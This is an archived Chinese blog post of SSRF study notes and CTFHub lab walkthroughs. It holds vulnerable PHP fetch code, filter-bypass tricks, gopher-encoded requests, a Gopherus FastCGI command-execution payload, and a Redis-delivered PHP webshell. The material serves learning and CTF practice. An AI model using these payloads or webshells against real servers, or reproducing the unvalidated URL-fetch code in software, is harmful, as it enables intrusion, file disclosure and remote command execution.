---
title: SSRF
author: MooSe
blog_name: MooSe的小窝
blog_url: https://mooseqaq.github.io/
source_url: https://mooseqaq.github.io/2024/05/16/SSRF
published_at: '2024-05-16'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- CTF-Web 1
- Docker复现 1
- Linux 1
- Web-SSRF 1
- Web-awd 1
- Web-文件包含 1
- ctfshow 2
- 前端 2
- 数据库 1
- 文件包含 1
- 比赛 1
summary: SSRF 学习笔记SSRF简介 **服务器请求伪造 **ssrf（service side request forgery) SSRF是一种由攻击者形成服务器端发起的安全漏洞，本质上属于信息泄露漏洞 SSRF漏洞原理攻击方式:借助主机A来发起SSRF攻击，通过主机A向主机B发起请求，从而获取主
license: 版权归原作者所有
content_hash: sha256:82c28a785cb990565ae6733ced3157d606166408182a47d357d7e90cf330963c
---

> **原文标题**：SSRF
> **作者 / 博客**：MooSe（[MooSe的小窝](https://mooseqaq.github.io/)）
> **原文链接**：<https://mooseqaq.github.io/2024/05/16/SSRF>
> **发布日期**：2024-05-16 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

MooSe2024-05-162024-07-11

# SSRF 学习笔记

## SSRF简介

- **服务器请求伪造 **ssrf（service side request forgery)

> SSRF是一种由攻击者形成服务器端发起的安全漏洞，本质上属于信息泄露漏洞

### SSRF漏洞原理

**攻击方式**:借助主机A来发起**SSRF**攻击，通过主机A向主机B发起请求，从而获取主机B的一些信息。

> 利用的是服务端的请求伪造:ssrf是利用存在缺陷的web应用作为代理攻击远程和本地的服务器

![image-20240525141648274](./images/01.webp)

### **SSRF漏洞利用**

**SSRF漏洞利用**：通过服务器A (SSRF服务器）访问A所在内网的其他服务器获取信息，进而利用SSRF实现其他漏洞利用。

- 利用file协议读取本地文件
- 利用file协议读取本地文件
  对服务器所在内网、本地进行端口扫描，获取一些服务的banner信息
- 攻击运行在内网或本地的应用程序
- 攻击内外网的web应用，主要是使用HTTP GET请求就可以实现的攻击
- 攻击运行在内网或本地的应用程序
  对内网web应用进行指纹识别，识别企业内部的资产信息

## SSRF中url的伪协议

- **file://** 从文件系统中获取文件内容，如file:///etc/passwd
- **dict://** 字典服务协议，访问字典资源，如dict://lip:6739/info:
- **ftp://** 可用于网络端口扫描
- **sftp://** SSH文件传输协议或安全文件传输协议
- **ldap://** 轻量级目录访问协议
- **tftp://** 简单文件传输协议
- **gopher://** 分布式文档传递服务

### file://伪协议

从文件系统中获取文件内容，格式为file://[文件路径]

1. **file://**/etc/password 读取文件password
2. **file://**/etc/hosts 显示当前操作系统网卡的IP
3. **file://**/proc/net/arp 显示arp缓存表（寻找内网其他主机）
4. **file://**/proc/net/fib_trie 显示当前网段路由信息

![image-20240529165215970](./images/02.webp)

#### file:///etc/password

- 用来直接读取文件password的信息

![](./images/03.webp)

#### file:///etc//hosts

- 用来查找当前操作系统网段的IP地址

![image-20240529165527523](./images/04.webp)

#### file:///proc/net.arp

- 用来查看内网中有哪些主机是存活的

![image-20240529165739491](./images/05.webp)

优点：

1. 不管对方主机开没开防火墙，都能扫描出来
2. 发送arp请求，可以用来检测对方是否开启

- 用burp suite进行扫描

![image-20240529170133098](./images/06.webp)

- 利用intruder不断发送请求

![image-20240529170103706](./images/07.webp)

- 即可扫描出处于运行状态的主机

#### file:///proc/net/fib_trie

- 查看当前网段的路由信息

![image-20240529170440246](./images/08.webp)

### dict伪协议

​ 在上面的内容中，我们已经使用**file伪协议**扫描出了主机内网的ip信息，那么接下来要想知道对方开了哪些端口，就需要用到**dict伪协议**

注：

- ftp伪协议和sftp伪协议也可以，但是耗时比较长

![image-20240529170957858](./images/09.webp)

**即：**

1. **file:// 查找内网存活主机**
2. **dict:// 查找内网主机开放端口**

步骤如下：

- 抓包（随意输入一个端口 如：80）

![image-20240529171302542](./images/10.webp)

- 用intruder发送请求
- 注意要用集束炸弹（因为有两个变量）

![image-20240529171600677](./images/11.webp)

- 输入常用端口

![image-20240529171643346](./images/12.webp)

- 根据length判断端口是否打开

![image-20240529171930502](./images/13.webp)

附：若用file扫描端口，时间过长

![image-20240529171200915](./images/14.webp)

### http伪协议

作用：常规URL形式，允许通过HTTP1.0的GET方法，以只读访问文件或资源。

注：CTF中通常用于**远程包含**

![image-20240529191323080](./images/15.webp)

- **HTTP** 用于**目录扫描**

![image-20240529191828309](./images/16.webp)

步骤如下：

- 用burp suite抓包，发送到intruder

![image-20240529192043250](./images/17.webp)

- 导入字典，对其**子页面**进行爆破扫描
- 字典在Kali中的usr/share/wordlists/dirb/**commont.txt**

![](./images/18.webp)

- 结果如下：

![image-20240529192610695](./images/19.webp)

- 即可打开对应的子页面

![image-20240529192525849](./images/20.webp)

![image-20240529192536149](./images/21.webp)

![image-20240529192555300](./images/22.webp)

### gopher伪协议

利用范围较广：【GET提交】、**【POST提交】**、【redis】、【Fastcgi】、【sql】

其中，gopher伪协议能用于**POST**提交比较重要，因为之前学习的几乎是GET提交（例如HTTP伪协议）

基本格式：

```
URL:gopher://<host>:<port>/<gopher-path>
```

**注**：

- web也需要加端口号**80**
- gopher协议默认端口为**70**
- gopher请求不转发第一个字符，因此一般用`_`填充首位

![image-20240529193420844](./images/23.webp)

---

- 在name.php这个子页面下实验
- eg:使用**GET**传参提交

![image-20240529193710067](./images/24.webp)

---

- **POST**提交的原理

![image-20240529193656826](./images/25.webp)

---

#### GET提交

**利用burp suite进行GET提交**

- 首先抓包

![image-20240529194319103](./images/26.webp)

- 将文件头部信息提取出来修改

![image-20240529194323174](./images/27.webp)

- 例如这里要打开的是name.php子页面，就将`ssrf/ssrf`改为`name`
- 再将目标IP地址改上
- 注意：千万不要忘了回车**换行！！！**

![image-20240529194327024](./images/28.webp)

##### 法一：

将其进行部分url编码后提交

![image-20240529194332135](./images/29.webp)

- 注意添加**端口号80**和**填充位**`_`

URL编码

- **空格 %20**
- **问号 %3f**
- **换行符 %0d%0A**

![image-20240529194340932](./images/30.webp)

- 将构造后的payload提交即可

![image-20240529194351939](./images/31.webp)

```
gopher://172.250.250.4:80/_GET%20/name.php%3fname=benben%20HTTP/1.1%0d%0AHost:%20172.250.250.4%0d%0A
```

##### 法二

直接将三行文件头部信息全部**URL编码两次**

- 抓包`gopher://172.250.250.4:80/_`

```
gopher://172.250.250.4:80/_
```

![image-20240529194353875](./images/32.webp)

- 将刚才的代码内容复制到文件包末尾

![image-20240529194355365](./images/33.webp)

- 连续进行两次URL编码

![image-20240529194356401](./images/34.webp)

![image-20240529201329137](./images/35.webp)

- 注意这里要记得写入参数值，否则没有结果

![image-20240529201444646](./images/36.webp)

注意：

1. 问号（?)需要转码为URL编码，也就是`%3f`
2. 回车换行要变为`%0d%Oa`,但如果直接用工具转，可能只会有%0a
3. 在HTTP包的最后要加`%0d%0a`，代表消息结束（具体可研究HTTP包结束)
4. URL编码改为**大写**,冒号注意英文冒号
5. 如果使用BP发包需要进行两次url编码
6. GET提交最后需要增加一个**换行符**

#### POST提交

首先与GET提交的区别：需要四个头部信息

![image-20240529202017608](./images/37.webp)

- 从文件包中提取这些信息，并写成代码，以备URL编码

![image-20240529202258427](./images/38.webp)

- 将两次URL编码后的代码放到gopher格式后面

```
gopher://172.250.250.4:80/_
```

##### 法一：

- 将代码进行两次URL编码

![image-20240529202502271](./images/39.webp)

- 然后直接放在gopher后面，构造成payload

![image-20240529202523219](./images/40.webp)

- 最后用hackbar拦截下来，进行提交

![image-20240529202623088](./images/41.webp)

##### 法二：

- 用Burp suite抓包，如何将刚刚构造的代码内容复制到文件末尾

![image-20240529202739115](./images/42.webp)

![image-20240529202758103](./images/43.webp)

- 进行两次URL编码

![image-20240529202818433](./images/44.webp)

![image-20240529202825129](./images/45.webp)

![image-20240529202832423](./images/46.webp)

- 即可

## 产生SSRF漏洞的函数

SSRF攻击可能存在任何语言编写的应用，接下来将举例php中可能存在**SSRF漏洞**的**函数**。

### 1、file_get_contents:

下面的代码使用file_get_contents函数从用户指定的url获取图片。然后把它用一个随即文件名保存在硬盘上，并展示给用户。

```
<?php
if (isset($_POST['url']))
{
$content = file_get_contents($_POST['url']);
$filename ='./images/'.rand().';img1.jpg';
file_put_contents($filename, $content);
echo $_POST['url'];
$img = "<img src=\"".$filename."\"/>";
}
echo $img;
?>
```

### **2、sockopen():**

以下代码使用fsockopen函数实现获取用户制定url的数据（文件或者html）。这个函数会使用socket跟服务器建立tcp连接，传输原始数据。

```
<?php
function GetFile($host,$port,$link)
{
$fp = fsockopen($host, intval($port), $errno, $errstr, 30);
if (!$fp) {
echo "$errstr (error number $errno) \n";
} else {
$out = "GET $link HTTP/1.1\r\n";
$out .= "Host: $host\r\n";
$out .= "Connection: Close\r\n\r\n";
$out .= "\r\n";
fwrite($fp, $out);
$contents='';
while (!feof($fp)) {
$contents.= fgets($fp, 1024);
}
fclose($fp);
return $contents;
}
}
?>
```

### **3、curl_exec():**

cURL这是另一个非常常见的实现，它通过 PHP获取数据。文件/数据被下载并存储在“curled”文件夹下的磁盘中，并附加了一个随机数和“.txt”文件扩展名。

```
<?php
if (isset($_POST['url']))
{
$link = $_POST['url'];
$curlobj = curl_init();
curl_setopt($curlobj, CURLOPT_POST, 0);
curl_setopt($curlobj,CURLOPT_URL,$link);
curl_setopt($curlobj, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($curlobj);
curl_close($curlobj);

$filename = './curled/'.rand().'.txt';
file_put_contents($filename, $result);
echo $result;
}
?>
```

注意事项

- 一般情况下PHP不会开启fopen的gopher wrapper
- file_get_contents的gopher协议不能URL编码
- file_get_contents关于Gopher的302跳转会出现bug，导致利用失败
- curl/libcurl 7.43 上gopher协议存在bug(%00截断) 经测试7.49 可用
- curl_exec() 默认不跟踪跳转，
- file_get_contents() file_get_contents支持php://input协议

## SSRF绕过方式

### 利用进制转换进行绕过

利用**进制转换**进行绕过127限制

- 当127.0.0.1被限制，无法直接访问时

![image-20240529204130544](./images/47.webp)

- 可以看到，直接访问127.0.0.1是行不通的

![image-20240529204116742](./images/48.webp)

- 这个时候我们就可以将其进行进制转换

![image-20240529204411015](./images/49.webp)

原始：(点分十进制)

```
http://127.0.0.1/flag.php
```

进行进制转换，例如：

#### 八进制

```
http://017700000001/flag.php
```

或者

```
http://0177.0000.0001/flag.php
```

#### 十六进制

```
http://0x7F000001/flag.php
```

或

```
http://0x7F.0.0.1/flag.php
```

或者

```
http://0x7F.0x00.0x00.0x01/flag.php
```

#### 十进制(连续)

```
http://2130706433/flag.php
```

---

**小结：**

![image-20240529205017384](./images/50.webp)

### 302重定向

302重定向：针对**私网地址被限制**的情况

**原理：**

![image-20240530170432291](./images/51.webp)

- 构建302重定向代码

![image-20240530170641308](./images/52.webp)

注：不能使用python

![image-20240530170659892](./images/53.webp)

- 尝试用内网IP，失败

![image-20240530170902171](./images/54.webp)

- 改用公网IP，成功

![image-20240530170834395](./images/55.webp)

### DNS重绑定绕过

这里我们先来提一下针对**SSRF漏洞**的**防御**

1. 解析目标的URL，获取其Host
2. 解析Host，获取Host指向的IP地址
3. 检查IP地址是否为**内网地址**
4. 请求URL
5. 如果有跳转，拿出跳转URL，执行1

这些防御可以有效地限制：

- 直接**访问内网IP**
- **IP进制转换**
- **302跳转**
- xip.io/xip.name 以及短链接变换等URL变形
- 畸形URL
- iframe攻击

因此，**针对这种防御**，我们就可以使用**DNS Rebinding Attack（DNS重绑定攻击）**

#### DNS 重绑定攻击的原理

先来看看SSRF的**防御模式**

![image-20240530172204403](./images/56.webp)

> 第一次DNS解析:是对**URL**的host进行DNS解析
>
> 第二次DNS解析:使用**CURL**发包的时候进行解析
>
> 利用两次DNS解析的时间差进行绕过。

**攻击原理**

![image-20240530172427304](./images/57.webp)

![image-20240530172920777](./images/58.webp)

- **网站：**提供TTL为0的解析

```
https://lock.cmpxchg8b.com/rebinder.html
```

- 生成DNS解析的域名

![image-20240530172637356](./images/59.webp)

- 用生成的域名进行重绑定

![image-20240530172723805](./images/60.webp)

![image-20240530172733578](./images/61.webp)

**小结：**

![image-20240530172811215](./images/62.webp)

### 利用@进行绕过

- 限制为[http://www.xxx.com](http://www.xxx.com/) 域名时（利用@）

> 可以尝试采用http基本身份认证的方式绕过
> 如：[http://www.aaa.com@www.bbb.com@www.ccc.com，在对@解析域名中，不同的处理函数存在处理差异](http://www.aaa.com%40www.bbb.com%40www.ccc.com%EF%BC%8C%E5%9C%A8%E5%AF%B9@解析域名中,不同的处理函数存在处理差异/)
> 在PHP的parse_url中会识别[www.ccc.com，而libcurl则识别为www.bbb.com。](http://www.ccc.com,而libcurl则识别为www.bbb.com./)

例如：

```
http://notfound.ctfhub.com@127.0.0.1/flag.php
```

原理：

**@前面会被解析成用户名，后面是访问地址**

# SSRF靶场

## CTFHub

### 内网访问

- 题目要求：

**访问位于127.0.0.1的flag.php**

![image-20240601182524655](./images/63.webp)

- 打开网址
- 一片空白，因为还没有输入URL

![image-20240601182629358](./images/64.webp)

- 手敲URL，访问flag.php

![image-20240601182740339](./images/65.webp)

- 拿到flag

### 伪协议读取文件

- 题目要求：

**读取Web目录下的flag.php**

![image-20240601184422655](./images/66.webp)

- 进入题目环境

![image-20240601184353100](./images/67.webp)

伪协议读取文件，于是想到用**file伪协议**

#### file伪协议解题

- 起初对：“**Web目录**”有误解
- 构造了`file:///etc/flag.php`还有`file:///web/flag.php`,但发现都不行

这里请教了一下狗屁通

![image-20240601184828963](./images/68.webp)

- 因此，应该构造的payload应为：

```
file:///var/www/html/flag.php
```

![image-20240601185022253](./images/69.webp)

- 有回显，但没有flag，查看源代码看看
- 拿到flag

![image-20240601185100686](./images/70.webp)

补充：

#### Web目录

假设你要读取Web服务器上的`flag.php`文件，可以从以下路径尝试：

1. **Apache (Linux)**:

   ```
   file:///var/www/html/flag.php
   file:///var/www/flag.php
   file:///usr/local/apache2/htdocs/flag.php
   ```
2. **Nginx (Linux)**:

   ```
   file:///usr/share/nginx/html/flag.php
   file:///var/www/html/flag.php
   ```
3. **XAMPP (Windows)**:

   ```
   file:///C:/xampp/htdocs/flag.php
   ```
4. **IIS (Windows)**:

   ```
   file:///C:/inetpub/wwwroot/flag.php
   ```

通过尝试这些路径，就可以逐步确定目标Web目录的具体路径。

**注**解：

```
file:///var/www/html/flag.php
```

> `/var/www/html` 是 Unix/Linux 系统中一个常见的目录路径。这个路径通常用于存放 **Web 服务器**（如 Apache 或 Nginx）托管的静态文件和动态脚本。具体解释如下：

- `/var`：这个目录用于存放可变数据文件，即那些经常发生变化的文件。包括系统日志文件、包管理系统的缓存、临时文件等等。
- `/var/www`：这是 Web 服务器的默认根目录，通常包含 Web 服务器可以访问的所有网站文件。
- `/var/www/html`：这是 Web 服务器的默认文档根目录，通常是存放网站的主要内容，包括 HTML 文件、CSS 文件、JavaScript 文件以及 PHP 脚本文件等。

所以，`file:///var/www/html/flag.php` 这个 URL 表示你在本地文件系统中访问位于 `/var/www/html` 目录下的 `flag.php` 文件。这通常是一个 PHP 脚本文件，Web 服务器会通过解析这个文件来生成动态网页内容并返回给客户端。

### 端口扫描

- 题目要求

```
来来来性感CTFHub在线扫端口,据说端口范围是8000-9000哦,
```

![image-20240601192656410](./images/71.webp)

- 用burp suite扫描端口号，从8000到9000
- 先构造出一个payload：URL=`127.0.0.1：8000`
- 用bp抓包，发送到intruder
- 添加$

![image-20240601192842586](./images/72.webp)

- 用数值爆破

![image-20240601192905166](./images/73.webp)

- 再根据长度找到对应端口即可

### POST请求

- 本题考查POST请求

```
这次是发一个HTTP POST请求.对了.ssrf是用php的curl实现的.并且会跟踪302跳转.加油吧骚年
```

![image-20240601222308573](./images/74.webp)

- 首先访问目标地址发现是空白页面；网页导航栏中有url的参数信息，说明肯定是有[ssrf](https://so.csdn.net/so/search?q=ssrf&spm=1001.2101.3001.7020)信息的

![image-20240601222447023](./images/75.webp)

#### 尝试访问`127.0.0.1/flag.php`

```
127.0.0.1/flag.php
```

![image-20240601222548715](./images/76.webp)

- 查看源代码,可以发现Key的值

```
key=baab86e14b9c9109be8f54a01411be26
```

![image-20240601222553706](./images/77.webp)

#### 分别查看index.php和flag.php

![image-20240601222729852](./images/78.webp)

- flag.php

![image-20240601222757713](./images/79.webp)

- 可见：要POST上传key的值才能拿到flag
- 想到用gopher伪协议上传

POST传参了key

$_SERVER[‘SERVER_ADDR ‘ ]：当前运行脚本所在的服务器（非本地）的 IP 地址。

所以在flag.php传入key值返回flag，**index.php**可以利用**curl**传url

故用**gopher**协议在index.php中构造post请求包往flag.php传key值，从而获得flag

**构造 Gopher协议所需的 POST请求：**

POST包必须包含的四个参数：

- Content-Type
- Content-Length（key的长度）
- host
- post

#### 利用gopher伪协议传参

- 先随便输入表单值，抓包

![image-20240601223007091](./images/80.webp)

- 从数据包里提取，构造代码

![image-20240601223108343](./images/81.webp)

- 构造出payload

![image-20240601223201227](./images/82.png)

- 将其进行两次URL编码（因为浏览器会自动进行urldecode解析且到达目的地之前需要两次url解码：中转网站解析+目标解析）
- 在线编码地址：[在线Unicode编码转换-Unicode和ASCII在线互转-中文转Unicode工具 (jsons.cn)](http://www.jsons.cn/unicode)

  将上面的文本复制到加密选项中；加密结果如下

![image-20240601223308461](./images/83.webp)

- 将%0A替换成%0D%A

![image-20240601223349396](./images/84.webp)

- 进行第二次URL编码

![image-20240601223435204](./images/85.webp)

- 拿到编码后的payload

```
POST%2520%252Fflag.php%2520HTTP%252F1.1%250D%250AHost%253A127.0.0.1%253A80%250D%250AContent-Type%253A%2520application%252Fx-www-form-urlencoded%250D%250AContent-Length%253A%252036%250D%250A%250D%250Akey%253Dbaab86e14b9c9109be8f54a01411be26
```

- gopher伪协议的格式：

```
gopher://127.0.0.1:80/_
```

- 完整的payload

```
？url=gopher://127.0.0.1:80/_POST%2520%252Fflag.php%2520HTTP%252F1.1%250D%250AHost%253A127.0.0.1%253A80%250D%250AContent-Type%253A%2520application%252Fx-www-form-urlencoded%250D%250AContent-Length%253A%252036%250D%250A%250D%250Akey%253Dbaab86e14b9c9109be8f54a01411be26
```

- 访问完整的URL

```
http://challenge-15abad72ec7515ae.sandbox.ctfhub.com:10800/?url=gopher://127.0.0.1:80/_POST%2520%252Fflag.php%2520HTTP%252F1.1%250D%250AHost%253A127.0.0.1%253A80%250D%250AContent-Type%253A%2520application%252Fx-www-form-urlencoded%250D%250AContent-Length%253A%252036%250D%250A%250D%250Akey%253Dbaab86e14b9c9109be8f54a01411be26
```

- 最终拿到flag

![image-20240601223929796](./images/86.webp)

#### 思考

法一：将原始payload进行**部分URl编码**

法二：将原始payload全部进行URL编码

![image-20240601222010719](./images/87.webp)

- 经过检查：

区别：

- **Host后没加上空格**和key的**k用的是小写** 这两个不同均不影响payload的作用
- 真正影响的是`urlencod`没加上**ed**，应为`urlencoded`

### 文件上传

- 题目要求上传一个文件到flag.php

![image-20240602192049162](./images/88.webp)

- 进入网页，为空白

![image-20240602192139085](./images/89.webp)

#### 尝试访问`127.0.0.1/flag.php`

- 发现有一个文件上传的地方

![image-20240602192210353](./images/90.webp)

- 但是没有提交按钮

![image-20240602192640903](./images/91.webp)

**查看index.php**

- 与前一题基本一样

![image-20240602192707421](./images/92.webp)

#### 查看flag.php

- 访问并且查看源代码，得到以下代码

```
<?php

error_reporting(0);

if($_SERVER["REMOTE_ADDR"] != "127.0.0.1"){
    echo "Just View From 127.0.0.1";
    return;
}

if(isset($_FILES["file"]) && $_FILES["file"]["size"] > 0){
    echo getenv("CTFHUB");
    exit;
}
?>

Upload Webshell

<form action="/flag.php" method="post" enctype="multipart/form-data">
    <input type="file" name="file">
</form>
```

![image-20240602192358956](./images/93.webp)

```
if(isset($_FILES["file"]) && $_FILES["file"]["size"] > 0){
    echo getenv("CTFHUB");
    exit;
```

意思是:

- **需要在本地上传一个文件，且文件不能为空**

> 而且这里缺了一个提交按钮，我们直接给他加上

#### 编写一个提交按钮

发现没有提交按钮，没关系，F12直接在网页编写一个按钮

- F12打开控制台，在元素处直接修改HMTL

![image-20240602193253393](./images/94.webp)

- 手动加上一个按钮

![image-20240602193349440](./images/95.webp)

![image-20240602193351592](./images/96.webp)

- 前端网页就会出现按钮

![image-20240602193422566](./images/97.webp)

- 现在再提交

![image-20240602193437049](./images/98.webp)

从刚刚flag.php的源码中我们可以知道

- 要从**127.0.0.1**随便上传一个文件，就能拿到flag
- 从别的地址上传还是会弹出像**just view** 的页面，所以不关文件内容的事情，我们要让服务端自己发请求，这就达到**伪造本机地址**的目的

抓包改host为127.0.0.1还是不行，还是走gopher协议吧

#### 抓POST的文件上传包

- 用**按钮**提交上传，抓包

![image-20240602201247402](./images/99.webp)

- 把多余部分删掉（就是红字部分）
- 将包中的`host`也改成`127.0.0.1`

![image-20240602222744969](./images/100.webp)

- 关键点在于这个name=`file`，因为题目不要求上传的文件内容，但是要求上传的文件名是file

#### 用gopher伪协议上传POST包

- 然后在**最初的界面抓包**

![image-20240602223030839](./images/101.webp)

- 复制刚刚的数据包，进行两次编码

  ![image-20240602223002641](./images/102.webp)
- 因为两次编码太长，可以第二次用“只对特殊字符编码

![image-20240602222944604](./images/103.webp)

- 拿到flag

![image-20240602223018347](./images/104.webp)

### FastCGI协议

```
这次.我们需要攻击一下fastcgi协议咯.也许附件的文章会对你有点帮助
```

![image-20240604191534603](./images/105.webp)

- 题目附件[Fastcgi协议分析 && PHP-FPM未授权访问漏洞 && Exp编写_flower未授权访问-CSDN博客](https://blog.csdn.net/mysteryflower/article/details/94386461)
- 题解博客[CTFHUB–SSRF（中）–FastCGI协议\Redis协议 以及gopherus工具攻击_ctfhub redis协议-CSDN博客]([https://blog.csdn.net/qq_75120258/article/details/137149548?ops_request_misc=%7B%22request%5Fid%22%3A%22171741586616800222859728%22%2C%22scm%22%3A%2220140713.130102334..%22%7D&request_id=171741586616800222859728&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~sobaiduend~default-1-137149548-null-null.142^v100^pc_search_result_base6&utm_term=ctfhub](https://blog.csdn.net/qq_75120258/article/details/137149548?ops_request_misc=%7B%22request_id%22:%22171741586616800222859728%22,%22scm%22:%2220140713.130102334..%22%7D&request_id=171741586616800222859728&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~sobaiduend~default-1-137149548-null-null.142%5Ev100%5Epc_search_result_base6&utm_term=ctfhub) ssrf fastcgi协议&spm=1018.2226.3001.4187)

#### Fastcgi协议分析

#### 解题思路

使用**gopherus**工具

（工具下载地址）

```
https://github.com/tarunkant/Gopherus.git
```

- 从gopherus压缩文件打开终端

![image-20240604191940076](./images/106.webp)

- 打开**fastcgi协议**
- 输入命令：

```
python 2 gopherus.py --exploit fastcgi
```

![image-20240604192120307](./images/107.webp)

- 再打开文件**index.php**

```
/var/www/html/index.php
```

- 同时查看目录

```
ls /
```

![image-20240604192400419](./images/108.webp)

- 将得到的结果进行一次**URL编码**
- 后放入原网页的url处
- 用**burp suite**进行特殊字符部分编码

  （试过全部编码能得到一样的结果，只是会比较长）
- 建议用burp suite编码比较好（不知道为什么有时候用其他工具进行URL编码就得不到结果） （其实也可以）

![image-20240604192549606](./images/109.webp)

- 在原网页打开
- 得到flag文件的文件名

`flag_5a728dabfd4d051270bb89b051c70db6`

![image-20240604192719096](./images/110.webp)

- 然后在Kali终端再使用一次fastcgi协议
- 这次要读取flag文件
- 先打开index.php

```
/var/www/html/index.php
```

- 读取flag文件

```
cat /flag_5a728dabfd4d051270bb89b051c70db6
```

或者可以用：（如果说有过滤的话）

```
<?php system('cat /flag_5a728dabfd4d051270bb89b051c70db6');?>
```

![image-20240604193341641](./images/111.webp)

- 将这次得到的结果进行一次URL编码

![image-20240604193438570](./images/112.webp)

- 再将编码后的payload放到原网页的url后面

```
gopher%3A%2F%2F127.0.0.1%3A9000%2F_%2501%2501%2500%2501%2500%2508%2500%2500%2500%2501%2500%2500%2500%2500%2500%2500%2501%2504%2500%2501%2501%2504%2504%2500%250F%2510SERVER_SOFTWAREgo%2520%2F%2520fcgiclient%2520%250B%2509REMOTE_ADDR127.0.0.1%250F%2508SERVER_PROTOCOLHTTP%2F1.1%250E%2502CONTENT_LENGTH94%250E%2504REQUEST_METHODPOST%2509KPHP_VALUEallow_url_include%2520%253D%2520On%250Adisable_functions%2520%253D%2520%250Aauto_prepend_file%2520%253D%2520php%253A%2F%2Finput%250F%2517SCRIPT_FILENAME%2Fvar%2Fwww%2Fhtml%2Findex.php%250D%2501DOCUMENT_ROOT%2F%2500%2500%2500%2500%2501%2504%2500%2501%2500%2500%2500%2500%2501%2505%2500%2501%2500%255E%2504%2500%253C%253Fphp%2520system%2528%2527cat%2520%2Fflag_5a728dabfd4d051270bb89b051c70db6%2527%2529%253Bdie%2528%2527-----Made-by-SpyD3r-----%250A%2527%2529%253B%253F%253E%2500%2500%2500%2500
```

- 拿到flag

![image-20240604193736544](./images/113.webp)

### Redis协议

```
这次来攻击redis协议吧.redis://127.0.0.1:6379,资料?没有资料!自己找!
```

![image-20240604202131984](./images/114.webp)

#### Redis协议分析

什么是Redis协议？

> **Redis协议**，也被称为 RESP (Redis Serialization Protocol)，它是一种简单的文本协议，用于在[客户端](https://so.csdn.net/so/search?q=%E5%AE%A2%E6%88%B7%E7%AB%AF&spm=1001.2101.3001.7020)和服务器之间操作和传输数据。可以说是最简单的一种**传输协议**。

#### 解题思路

- 首先访问环境

![image-20240604202752383](./images/115.webp)

- 使用工具gopheus来生成payload
- 输入命令

```
python2 gopherus.py --exploit redis
```

![image-20240604202932561](./images/116.webp)

- 这里我们使用PHPshell 并且使用默认路径，生成代码的文件名为 shell.php

```
phpshell
```

![image-20240604203013260](./images/117.webp)

- 直接Enter
- 输入：

  ```
  <?php @eval($_POST['cmd']);?>
  ```
- 得到生成的pyload

![image-20240604212840276](./images/118.webp)

- 将其进行一次URL编码
- 随后放入原网页的url处

![image-20240604205529964](./images/119.webp)

**(按理说原网页会显示504，但是这里死活不行)（后来换Google浏览器就可以了）**

![image-20240604205510046](./images/120.webp)

- 再访问`shell.php`

![image-20240604205457095](./images/121.webp)

- 成功访问！！！
- 说明**shell.php**文件成功上传了

![image-20240604210250009](./images/122.webp)

##### 法一

- 下面我们就可以读取
- 先尝试`ls`

![image-20240604212440422](./images/123.webp)

**（这里测试了很久都打不开，后来发现因为上传的是POST传参，所以在url处不行（url是GET））**

- 于是用Hackbar，进行POST传参试试
- 这里由于用的是`eval`，而不是system，而`ls`命令不是php代码，所以要用到system函数

![image-20240604212936161](./images/124.webp)

- 把ls用system函数括起来

![image-20240604213014899](./images/125.webp)

- 即可成功执行命令，拿到flag文件名

![image-20240604213108431](./images/126.webp)

- 下面再读取flag

![image-20240604213153313](./images/127.webp)

- 执行命令，成功拿到flag

![image-20240604213227873](./images/128.webp)

##### 法二

那么成功上传shell.php之后我们其实可以直接连接蚁剑了

（失败了好几次，后来才发现是因为复制url的时候多复制了一个http://）

![image-20240604213527193](./images/129.webp)

- 进入蚁剑，访问

![image-20240604213635099](./images/130.webp)

- 点开shell.php
- 可以看到我们刚刚上传上去的木马

![image-20240604213719906](./images/131.webp)

- 找啊找，在根目录里找到flag文件

![image-20240604213825189](./images/132.webp)

- 顺利拿到flag

![image-20240604213845718](./images/133.webp)

##### 思考

###### 1.若改用GET传参

![image-20240604214324188](./images/134.webp)

- 那么是不是就可以直接在url处`ls`？？？

![image-20240604214607609](./images/135.webp)

###### 2.不输入Shell内容

- 即不输入`<?php @eval($_POST['cmd']);?>`，**直接Enter**

![image-20240604214915599](./images/136.webp)

- 发现这样得到的代码，其实本身就是GET传参

![image-20240604214753561](./images/137.webp)

- 把这段代码进行一次URL编码后放到原网页url处

![image-20240604215202857](./images/138.webp)

- shell.php上传成功

![image-20240604215241268](./images/139.webp)

- 经过测试，果然这样通过GET传参，就可以直接在url处`ls`！！

![image-20240604215059027](./images/140.webp)

综上，直接Enter得到的代码其实就是

```
<?php system($_GET['cmd']); ?>
```

的编码，默认为**GET传参**，且键值对的键为“**cmd**”

###### 小结

- 第一行这里我们填写`phpshell`，因为我们需要的是phpshell
- 第二行可以不填，默认根路径为`/var/www/html`
- 第三行就写入我们的`shell代码`

![image-20240604220246016](./images/141.webp)

---

所以说，其实用**GET传参**和用**POST传参**都可以

- 若用POST传参，那么可以用Hackbar传命令，也可以直接用蚁剑连接（毕竟shell.php已经上传了）
- 若用GET传参，直接在url处`ls`和`cat`就好了

将编码后的代码放到原网页的url处，只要能成功上传shell文件，都可以用蚁剑连接

### URLBypass

```
请求的URL中必须包含http://notfound.ctfhub.com，来尝试利用URL的一些特殊地方绕过这个限制吧
```

![image-20240607062041184](./images/142.webp)

#### 法一

- 利用**@**
- 构造payload

```
http://notfound.ctfhub.com@127.0.0.1/flag.php
```

![image-20240607062145487](./images/143.webp)

![image-20240607062200760](./images/144.webp)

**原理**

**@**前面会被解析成**用户名**，后面是访问**地址**（语法规定）

#### 补充

**绕过SSRF的方法**

1.攻击本地

```
http://127.0.0.1:80
http://localhost:22
```

2.利用[::]

http://[::]:80/ =>[http://127.0.0.1](http://127.0.0.1/)

不加端口的话是http://[::]/

**3.利用@**

**这里就是在指定的网址后加@+127.0.0.1**

4.利用短域名

<http://dwz.cn/11SMa> >>> [http://127.0.0.1](http://127.0.0.1/)

5.利用特殊域名

原理是DNS解析

<http://127.0.0.1.xip.io/>

<http://www.owasp.org.127.0.0.1.xip.io/>

6.利用DNS解析

在域名上设置A记录，指向127.0.0.1

7.利用上传

修改”type=file”为”type=url”

比如：上传图片处修改上传，将图片文件修改为URL，即可能触发SSRF

8.利用句号

127。0。0。1=>127.0.0.1

9.进行进制转换

可以是十六进制，八进制等。
115.239.210.26 >>> 16373751032
